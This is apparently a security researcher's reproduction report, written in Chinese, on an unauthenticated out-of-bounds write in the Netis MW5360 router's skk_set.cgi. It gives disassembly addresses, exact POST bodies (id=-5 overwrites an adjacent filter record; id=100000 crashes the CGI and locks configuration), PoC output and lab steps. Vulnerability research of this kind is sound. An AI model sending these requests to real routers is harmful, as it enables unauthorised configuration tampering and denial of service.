# VULN-mw5360-50-oobw-loopsettbl-list-id —— Netis MW5360 V1.0.1.7563 skk_set.cgi 列表记录 id 未校验越界写与未认证 DoS（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 `skk_set` → `loop_set` → `setTblList`（0x41653c）→
  `loop_setTbl`（0x41552c）。列表型 MIB 描述符（type ≥ 0x12，如 `urlFilterList`、
  `macFilterList`）的 `mod` 分支从表单取 `id`，用 `atoi(id) - 1` 算出记录下标后
  **不做任何边界检查**，直接拿它乘 stride 加到 pMib 上当作记录指针：

  ```
  id      = get_form_value(params, "id")                       0x4158d8..0x4158e8
  idx     = atoi(id) - 1                                       0x415908..0x41591c
  target  = pMib + desc.offset + desc.stride * idx             0x415974..0x415990
  loop_setTbl(params, record, desc->subdesc, target)           0x4159a4
  ```

  同一个 `atoi(id) - 1` 的无校验索引也用在 `del` 分支（0x4159ec..0x415b94）。
  作为对照，`add` 分支在 0x415650..0x415690 有 `count < size / stride` 的检查
  （`divu` + `mfhi/mflo` + `andi 0xffff`），`mod` 分支没有。**CWE-787（越界写）/
  CWE-129（数组索引未校验）**。
  - `urlFilterList=mod&id=-5`：`idx = -6`，`target = pMib + 0x3119 + 0xa7*(-6)
    = pMib + 0x2d2f`。`urlFilterList` 记录基址是 pMib+0x3119（stride 0xa7=167），
    `macFilterList` 基址是 pMib+0x2cde（stride 0x2d=45），记录 1 的区间为
    `0x2d0b..0x2d37`；`0x2d2f = 记录 1 + 36`。请求里带的子字段写到记录内偏移 36 起：
    `comment`（子描述符偏移 0、类型 16 = Base64）解码出的 8 个 `0x51`（`'Q'`）
    落在记录 1 的 offset 36..43 上，正好是 `macAddr[3..5]`（36..38）、`day`（39..40）、
    `time` 前缀（41..43）。`skk_get.cgi` 读回同一容器内**相邻列表**：
    `macFilterList[1].macAddr "00:11:22:51:51:51"`、`macFilterList[1].day "20817"`
    （0x5151）、`macFilterList[1].time "346:57-01:21"`，而 `urlFilterList[0]` 本身
    （`comment "b2sy"`、`url "YWJj"`）一字未动。
  - `urlFilterList=mod&id=100000`：`idx = 99999`，`target` 落到 MIB 映射之外 →
    SIGSEGV。二进制自带 segv_handler（0x407190）在 boa.log 记
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，CGI 死在请求中途（HTTP 200、空 body），
    留下 `/var/tmp/lock_all.lock`，之后**所有** `skk_set.cgi` 请求返回 `["LOCK"]`，
    直到进程外有人清锁；boa 本身仍服务（`/login.html` 200）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，body
  `mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=mod&id=<n>&url=...&day=...&
  time=...&comment=...`。全程不带 Cookie；`skk_get.cgi` 的 `routerState` 返回
  `"login_flag":"0"`（未授权可达）。`urlFilterList` 是 `CGI_SET_FUNC_MAP`（0x43b2a0）
  第 36 项（0x428178，f1..f4 全 0），`macFilterList` 是第 27 项（0x4280f8，f1..f4 全 0）：
  这两个表项没有回调，`loop_set` 的 `f1 == 0` 分支直接走到 `setTblList`（0x419594）。
- 证据：
  - `evidence/VULN-mw5360-50-oobw-loopsettbl-list-id.pcap` —— 214 帧真实抓包，
    106392 字节，sha256 `beedcfb323769b0c0504986ec6e81eae73078674aeb133895192d8ffe3adda6e`，
    本次运行 nonce `RV-d77e889ecc965af2d62e0c0b`（PCAP 原始字节里出现 12 次，repro-verify 已校验）
  - `poc/vuln-mw5360-50-oobw-loopsettbl-list-id.py` —— 独立可跑，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5 (High)**
  （照 VULN-mw5360-23/29/42 的计法：只计已验证的「未认证单请求稳定打死 CGI + 锁死
  skk_set.cgi」的 A:H。越界写在数据层可观测地改写了相邻 `macFilterList` 记录
  （Integrity 可观测），但未证控制流；若把该数据层篡改计为 I:H，向量为
  `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = 9.1。本报告按 7.5 计。）
- 与同固件其他条目的区别：
  - 不是 `VULN-mw5360-29`（那条根因是 `setTblList` 对 **`wl_idx`** 索引无范围检查，
    记录指针按 `wl_idx*0xb98` 算到 wlan 数组外；本条根因是 `loop_setTbl` 列表分支
    对 **`id`** 表单字段的 `atoi(id)-1` 无范围检查，记录指针按
    `desc.offset + desc.stride*idx` 算到 urlFilterList 数组外，入口、字段、代码地址
    都不同：0x415908..0x4159a4 对 0x416594..0x4165e8）
  - 不是 `VULN-mw5360-23`（`urlFilterList` 记录内 `comment` 字段 Base64decode 后的
    无界 `strcpy` 越过 32 字节字段；那条用 `add`，本条用 `mod` 且 `comment` 本身
    完全在字段内——越界的是**记录指针**）
  - 不是 `VULN-mw5360-01..04/27/34/43/44/80..82` 那类命令注入（本条表项 h1..h4 全 0，
    不走 shell），也不是 `VULN-mw5360-44`（那是 `url_filter` 应用里 url 校验流程的
    命令注入，入口与字段都不同）
  - 不是 `CVE-2026-152159` / `CVE-2026-76071` / `VULN-mw5360-41/42/48`
    （那些是 `loop_setTbl` 的某个 type 分支里的栈/字段越界，本条是列表分支的索引算术）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里是 `flags=1`，
  `IGD_GetCgiHandler`（0x407900）在该镜像默认 MIB 下放行（与 VULN-mw5360-01 相同的
  认证边界）。
- **无需非默认配置**：容器启动后的出厂 MIB 即可触发（`macFilterNum=0`、
  `urlFilterNum=0`）。对照组先按正常 `add` 路径写入 2 条 `macFilterList` 记录和
  1 条 `urlFilterList` 记录——它们本身也证明了未登录即可改配置。
- **两个列表必须都放记录**（为让越界写可被 `skk_get` 读回）：`macFilterList[1]`
  是 `target` 落在 `macFilterList` 数组内的受害者记录。不放也可以触发崩溃
  （`id=100000`），但越界写的可读回证据需要它。
- **选择器字段**：`loop_set` 只在本次请求里出现某个 setter 表项名字时才会走
  `setTblList`。本 PoC 的发 `urlFilterList=mod`（`CGI_SET_FUNC_MAP` 第 36 项，
  f1..f4 全 0，无副作用）。`id`、`url`、`day`、`time`、`comment` 都不是 setter 名字。
- **字段编码**：`comment`、`url` 是 base64 字段（type-16 分支，表单里按 Web UI 的
  写法传 base64）；`day` 为 type-1（half）、`time` 为 type-14。`mod` 分支把请求中
  出现的子字段按各自在**子描述符**里的偏移写到 `target + offset` 上。
  子描述符（libapmib 的 0x44 字节描述符数组）实测为：
  - `urlFilterList` 子表（libapmib 数组 0x3637c）：`comment` off 0 size 32（type16）、
    `rule` off 32（type0）、`url` off 33 size 128（type16）、`day` off 161 size 2（type1）、
    `time` off 163 size 4（type14）→ 记录长 167 = stride 0xa7 ✓
  - `macFilterList` 子表（libapmib 数组 0x36514）：`comment` off 0 size 32（type16）、
    `rule` off 32、`macAddr` off 33 size 6（type4）、`day` off 39 size 2、`time` off 41
    size 4 → 记录长 45 = stride 0x2d ✓
  - 因此 `urlFilterList=mod&id=-5` 的 `comment=base64('QQQQQQQQ')`（解码 8 × 0x51 + NUL）
    从 `target = 记录 1 + 36` 开始写，覆盖 `macAddr[3..5]`、`day`、`time`；
    `day` 成了 0x5151 = 20817 与读回一致。
- **边界（在同一镜像的其它全新容器中试过）**：
  - `urlFilterList=mod&id=1`（合法下标）→ `["SUCCESS"]`，只改 `urlFilterList[0]`
    的 `comment`（读回 `b2sy`），`macFilterList` 不动，无 segv（对照）
  - `urlFilterList=mod&id=-5` → `["SUCCESS"]`，越界写命中 `macFilterList[1]`（见上），
    无 segv（此时还没有越过映射页）
  - `urlFilterList=mod&id=100000` → SIGSEGV（HTTP 200 空 body + segv_handler 行）
  - `urlFilterList=del&id=100000` → `["SUCCESS"]`、无 segv；`del` 分支的
    `atoi(id)-1` 同样没有范围检查（0x4159ec..0x415b94），但该值进入循环条件
    `i < count` 后不满足、不写；只观察到 count 被减（后续 `skk_get` 读回
    `urlFilterNum=0` 而记录字节还在）——纯逻辑缺陷，不在本条计分内，见 §7
- **崩溃后的状态**：`setTblList` 在写之前拿了 `apmib_sem_lock`；进程被 SIGSEGV
  打断后 `/var/tmp/lock_all.lock` 留下（0 字节），此后所有 `skk_set.cgi` 请求
  返回 `["LOCK"]`；boa 本身仍在服务（`/login.html` 仍 200）。
- **只测了 `urlFilterList` 这一个列表**：`macFilterList` 及同样 type≥0x12 的
  `ipFilterList`/`portFwList` 等列表理论上同路径，未逐一验证（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs；`/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static）
- 容器启动：`docker run -itdP --name mw5360_w7a7 <镜像>`，
  `docker port mw5360_w7a7 80/tcp` 得宿主端口 56644
- 容器内观测（lab 特有）：本镜像只 `EXPOSE 80/tcp`，因此 PoC 用
  `docker exec <容器> /hostbin/busybox sh -c "grep -c segv_handler /var/log/boa.log"`
  与 `test -e /var/tmp/lock_all.lock` 读容器内日志/锁文件确认崩溃；
  该步骤只用于 lab 观测。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（基线要求：boa.log 无 segv_handler 行、/var/tmp/lock_all.lock 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7a7 "$IMG"
PORT=$(docker port mw5360_w7a7 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200：
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-50-oobw-loopsettbl-list-id.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写入 MANIFEST 即为 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-50-oobw-loopsettbl-list-id.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-50-oobw-loopsettbl-list-id \
    --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-50-oobw-loopsettbl-list-id.pcap`，214 帧，106392 字节
- sha256：`beedcfb323769b0c0504986ec6e81eae73078674aeb133895192d8ffe3adda6e`
- 本次运行 nonce：`RV-d77e889ecc965af2d62e0c0b`（`X-Repro-Nonce` 头，PCAP 原始字节里
  共出现 12 次，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56644,http -Y http`，全部从 127.0.0.1 临时
  端口发往 127.0.0.1:56644）：
  - frame 5 → 23: `GET /cgi-bin/skk_get.cgi?...app=routerState`，200，`login_flag=0`
  - frame 33 → 37: `POST /cgi-bin/skk_set.cgi`，
    `mode_name=skk_set&app=mac_filter&wl_link=0&macFilterList=add&macFilterList_set=add&
    comment=bTE%3D&rule=0&day=1,2,3,4,5,6,7&time=0,0,23,59&macAddr=00:11:22:33:44:55`
    → 200，`["SUCCESS"]`
  - frame 47 → 51: 同上，`comment=bTI%3D`、`macAddr=00:11:22:33:44:66` → 200 `["SUCCESS"]`
  - frame 60 → 64: `app=url_filter`、`urlFilterList=add&urlFilterList_set=add&url=YWJj&
    day=1,2,3,4,5,6,7&time=0,0,23,59&comment=b2s%3D` → 200 `["SUCCESS"]`
  - frame 73 → 91: `GET ...app=routerState`，200，读回 `macFilterNum=2`、
    `macFilterList[1]={"id":"2","comment":"bTI=","rule":"0","macAddr":"00:11:22:33:44:66",
    "day":"1","time":"00:00-578:09"}`、`urlFilterNum=1`、`urlFilterList[0].url="YWJj"`
  - frame 101 → 105: `app=url_filter&urlFilterList=mod&id=1&url=YWJj&day=...&time=...&
    comment=b2sy`（对照，合法下标）→ 200 `["SUCCESS"]`
  - frame 113 → 131: `GET ...routerState`，200，`urlFilterList[0].comment="b2sy"`，
    `macFilterList[1].macAddr="00:11:22:33:44:66"`（未受影响）
  - frame 140 → 145: `app=url_filter&urlFilterList=mod&id=-5&url=V1dXV1dXV1c%3D&
    day=1,2,3,4,5,6,7&time=0,0,23,59&comment=UVFRUVFRUVE%3D`（触发 A，越界写）→ 200 `["SUCCESS"]`
  - frame 153 → 171: `GET ...routerState`，200，读回
    `macFilterList[1].macAddr="00:11:22:51:51:51"`、`macFilterList[1].day="20817"`、
    `macFilterList[1].time="346:57-01:21"`；`urlFilterList[0].comment="b2sy"`、
    `url="YWJj"` 不变
  - frame 180 → 185: 同 frame 140 但 `id=100000`（触发 B）→ 200，**空 body**
    （CGI 死在打印状态字之前）
  - frame 195 → 199: 普通 `urlFilterList=mod&id=1` 请求 → 200，`["LOCK"]`
  - frame 207 → 209: `GET /login.html` → 200（boa 本身没死）
- 含 `X-Repro-Nonce` 帧：5, 31, 45, 59, 73, 99, 113, 139, 153, 179, 193, 207

### 5.2 关键响应 / 产物

PoC 在独立 fresh 容器上以同一 nonce 重放的输出（与抓包 run 的检查序列一致）：

```
[PASS] baseline: boa.log has no segv_handler line and no lock_all.lock: segv_count=0 lock=False
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] baseline: macFilterNum=0 and urlFilterNum=0 (fresh MIB): macFilterNum=0 urlFilterNum=0
[PASS] control setup: add 2 macFilterList + 1 urlFilterList records -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control setup: skk_get shows macFilterNum=2, macFilterList[1].macAddr=00:11:22:33:44:66: ... "macAddr":"00:11:22:33:44:66","day":"1","time":"00:00-578:09"
[PASS] control setup: skk_get shows urlFilterNum=1, urlFilterList[0].url=YWJj: ... "comment":"b2s=","rule":"0","url":"YWJj" ...
[PASS] control: urlFilterList=mod&id=1 -> ["SUCCESS"], no segv: HTTP 200 body='["SUCCESS"]' segv_count 0->0
[PASS] control: urlFilterList[0].comment becomes b2sy (base64 of ok2), macFilterList intact: ... "comment":"b2sy" ... "macAddr":"00:11:22:33:44:66"
[PASS] trigger A: urlFilterList=mod&id=-5 -> ["SUCCESS"], no segv: HTTP 200 body='["SUCCESS"]' segv_count 0->0
[PASS] trigger A: macFilterList[1].macAddr becomes 00:11:22:51:51:51 (0x51='Q') and day 20817: ... "macAddr":"00:11:22:51:51:51","day":"20817","time":"346:57-01:21"
[PASS] trigger A: urlFilterList record itself unchanged (comment still b2sy, url YWJj) ...
[PASS] trigger B: urlFilterList=mod&id=100000 does not return ["SUCCESS"] (CGI dies): HTTP 200 body=''
[PASS] trigger B: boa.log gains skk_set.cgi segv_handler line: segv_count 0->1 tail=... ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] trigger B: /var/tmp/lock_all.lock left behind by the dead CGI: lock=True
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi urlFilterList=mod&id=-5 wrote past the urlFilterList array into macFilterList[1] (macAddr 00:11:22:51:51:51, day 20817=0x5151): loop_setTbl 0x4158b8..0x4159a4 uses atoi(id)-1 without bounds check -> target=pMib+0x3119+0xa7*(-6)=pMib+0x2d2f == macFilterList[1]+36, comment@0 type16 writes 8 x 0x51 at offsets 36..43 over macAddr[3..5]/day/time; id=100000 -> HTTP 200 empty body, boa.log './skk_set.cgi(segv_handler+0x40)[0x4071d0]', /var/tmp/lock_all.lock left, next skk_set -> ["LOCK"]; id=1 control -> ["SUCCESS"]; login_flag=0
```

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 setter 表 `CGI_SET_FUNC_MAP`
  0x43b2a0（20 字节表项 `{name, f1, f2, f3, f4}`）。`urlFilterList` 表项在 0x428178
  （第 36 项，f1..f4 全 0），`macFilterList` 在 0x4280f8（第 27 项，f1..f4 全 0）：
  `loop_set` 的 `f1 == 0` 分支不调用它们，直接走到
  `setTblList(params, &entry)`（0x419594）。
- `setTblList`（0x41653c）→ 0x416618 `loop_setTbl(params, record, 0x43d5d8 /*mib_table*/, pMib)`
  （`lui 0x44 / addiu -0x2a28` = 0x43d5d8；pMib = `*(u32*)0x43b8e0` = `lui 0x44; lw -0x4720`）。
- `loop_setTbl`（0x41552c）的列表分支（descriptor type ≥ 0x12，0x4155d8 `sltiu 0x12` /
  0x4155e0 `bnez` 跳到 0x415e14 的非列表路径）：
  - 0x415610 `lbu` 取列表当前计数到 `0x28($fp)`；
  - 0x415618..0x415630 `strcmp(value, "add")`（0x4277d0），不等则跳 0x4158b8；
  - `add` 分支：0x415650..0x415690 `lhu size / lhu stride` → `divu` → `andi 0xffff`
    → `slt count, total`，0x415690 `bnez` 不满足就返回 1（**有上限检查**）；
  - 0x4158b8..0x4158d0 `strcmp(value, "mod")`（0x427a7c），不等则跳 0x4159b4；
  - `mod` 分支：
    - 0x4158d8 `lw a0, 0x1d8($fp)`；0x4158dc..0x4158e4
      `get_form_value(params, "id")`（字符串 0x427a80）；
    - 0x4158ec..0x415900 空指针则返回 1；
    - 0x415908..0x41591c `atoi(id)` → `addiu $t8, $t8, -1` → 存 `0x2c($fp)`
      （**没有任何与计数/总容量的比较**）；
    - 0x415920..0x415990 取 `desc.offset`（`lw 0x30($t8)`）和 `desc.stride`
      （`lhu 0x3a($t8)`），`mult`/`mflo` 得 `stride * idx`，`addu` 到 offset 上，
      再加 pMib（`0x1e4($fp)`）；
    - 0x415994..0x4159a4 `loop_setTbl(params, record, desc->subdesc, target)`；
    - 0x4159ac `j 0x415dd8` 结束。
  - 0x4159b4..0x4159c8 是 `strcmp(value, "del")`（0x427a84）→ 0x4159ec 同样
    `get_form_value("id")` + `atoi(id)-1`（0x415a10..0x415a40 取 `0x30`/`0x3a` 算基址），
    同样无范围检查（0x415b80 起为拷贝循环）。
- 列表子描述符（libapmib.so 0x44 字节描述符数组，`loop_setTbl` 递归用）：
  `urlFilterList` 子表 @0x3637c：`comment`(16, off 0, size 32)、`rule`(0, 32)、
  `url`(16, 33, 128)、`day`(1, 161, 2)、`time`(14, 163, 4)；
  `macFilterList` 子表 @0x36514：`comment`(16, 0, 32)、`rule`(0, 32)、
  `macAddr`(4, 33, 6)、`day`(1, 39, 2)、`time`(14, 41, 4)。
- 越界写实证（数据层）：`urlFilterList` 主描述符 offset 0x3119、stride 0xa7；
  `id=-5` → `idx=-6` → `target = pMib + 0x3119 + 0xa7*(-6) = pMib + 0x2d2f`；
  `macFilterList` 主描述符 offset 0x2cde、stride 0x2d，记录 1 为 `0x2d0b..0x2d37`；
  `0x2d2f = 0x2d0b + 36`。`comment` 子字段（子描述符 off 0）解码出 8 × 0x51
  写到 offset 36..43：`macAddr[3..5]`（36..38）= 0x515151、`day`（39..40）= 0x5151 = 20817、
  `time` 前 3 字节（41..43）= 0x515151；与 `skk_get` 读回的
  `macAddr "00:11:22:51:51:51"`、`day "20817"`、`time "346:57-01:21"` 一致。
- 崩溃实证：`id=100000` → `idx=99999` → `target = pMib + 0x3119 + 0xa7*99999`
  ≈ pMib + 16.7 MB，在 MIB 映射外 → SIGSEGV；二进制自带 `segv_handler`（0x407190）
  打印 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（boa.log 新增 1 行，segv_count 0→1）；
  本镜像字符串里有 `/tmp/lock_all.lock` 与 `["LOCK"]`，与实测
  `/var/tmp/lock_all.lock`（/tmp→/var/tmp 的符号链接）和 `["LOCK"]` 响应一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读容器 boa.log + lock 文件 + macFilterNum/urlFilterNum | 无 segv 行、无 lock、计数 0 | segv_count=0，lock=False，macFilterNum=0，urlFilterNum=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | add 2 macFilterList + 1 urlFilterList 记录 | `["SUCCESS"]`，读回 2 条/1 条 | 均 `["SUCCESS"]`，读回见 §5.1 frame 91 |
| 对照 2 | `urlFilterList=mod&id=1&comment=b2sy&...` | `["SUCCESS"]`，只改 `urlFilterList[0]`，无 segv | `comment=b2sy`，mac 不动，segv 0→0 |
| 触发 A | `urlFilterList=mod&id=-5&url=...&comment=UVFRUVFRUVE%3D&day=...&time=...` | `["SUCCESS"]`，`macFilterList[1]` 被改写，无 segv | `macAddr=00:11:22:51:51:51`，`day=20817`，`time=346:57-01:21`，segv 0→0 |
| 触发 B | `urlFilterList=mod&id=100000&...` | HTTP 200 空 body，segv_handler +1，lock 出现 | 空 body，segv 0→1，lock=True |
| 崩溃后 | 再发普通 skk_set | `["LOCK"]` | `["LOCK"]` |
| 存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「未登录成语境 + 合法 id 对照正常 + `id=-5` 越界写可读回 + `id=100000`
稳定崩掉 CGI + 崩后 `["LOCK"]` + PCAP 含本次 nonce」→ PASS（`repro-verify.sh` 严格判读）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机相同代码路径。
- **未证明控制流（不声称 RCE）**：越界写只证到「能改写相邻 `macFilterList` 记录的字段」；
  单个请求写入的子字段数量受表单字段集限制，能否借 `id`/子字段长度精确落到返回地址或
  函数指针未做，也未做 ROP。
- **未枚举全部列表**：只验证了 `urlFilterList`。`macFilterList`、`ipFilterList`、
  `portFwList`、`ipv6FilterList`、`qosList` 等其它 type≥0x12 的列表走同一段
  `loop_setTbl` 列表分支的 `mod` 代码（0x4158b8..0x4159a4），理论上同样可越界，
  未逐条实测。
- **`del` 分支未算入**：`del&id=100000`（`urlFilterNum=1` 时）→ `["SUCCESS"]`、
  无 segv，随后 `skk_get` 读回 `urlFilterNum=0`（计数被减、记录字节还在）——同一处
  `atoi(id)-1` 无校验的另一个可观测后果；`del&id=0`（idx=-1）→ `["SUCCESS"]`、无 segv，
  `memcpy` 环把 `record[0]` 拷到 `record[-1]`（pMib+0x3072 起 0xa7 字节），
  `skk_get` 读回 `urlFilterMode` 由 `1` 变 `129`（0x81）——同一条无校验索引的第三个
  可观测后果。两者与触发 A 同根因（`loop_setTbl` 列表分支对 `id` 无范围检查），
  未单独立条，也不计入本条的 A:H 计分。
- **未逐值枚举崩溃/越界边界**：正式抓包 run 用的是 `id=-5`（写入）与 `id=100000`
  （崩溃）；其它负值、atoi 溢出值（如 2^31-1）未逐一测。
- **未测崩溃边界值最小的 `id`**：`idx` 多大会刚好越过 MIB 映射未知。
- **未测崩溃后的恢复条件**：`/var/tmp/lock_all.lock` 删除后 skk_set 是否恢复未做。
- **未测 MIB 持久化**：越界写改掉的 `macFilterList[1]` 字段是否会被 apmib 落盘未测。
- **未测 `setTblList` 的 `wl_idx` 分支与本条组合**：本 PoC 不发 `wl_idx`；
  带 `wl_idx` 时还会先走一次 `mib_wlan_table`（VULN-mw5360-29 那条），未组合测试。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-29-oobw-settbllist-wlidx.md`（`setTblList` 的
  `wl_idx` 无边界索引）、`REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（同
  `loop_setTbl` type-16 分支的字段溢出）、`REPORT-VULN-mw5360-42-oobw-settbl-ntpservip.md`
  （同 `loop_setTbl` 其它 type 的越界写）
- 相关公开 CVE 背景：`CVE-2026-144285`（隐藏 CGI）
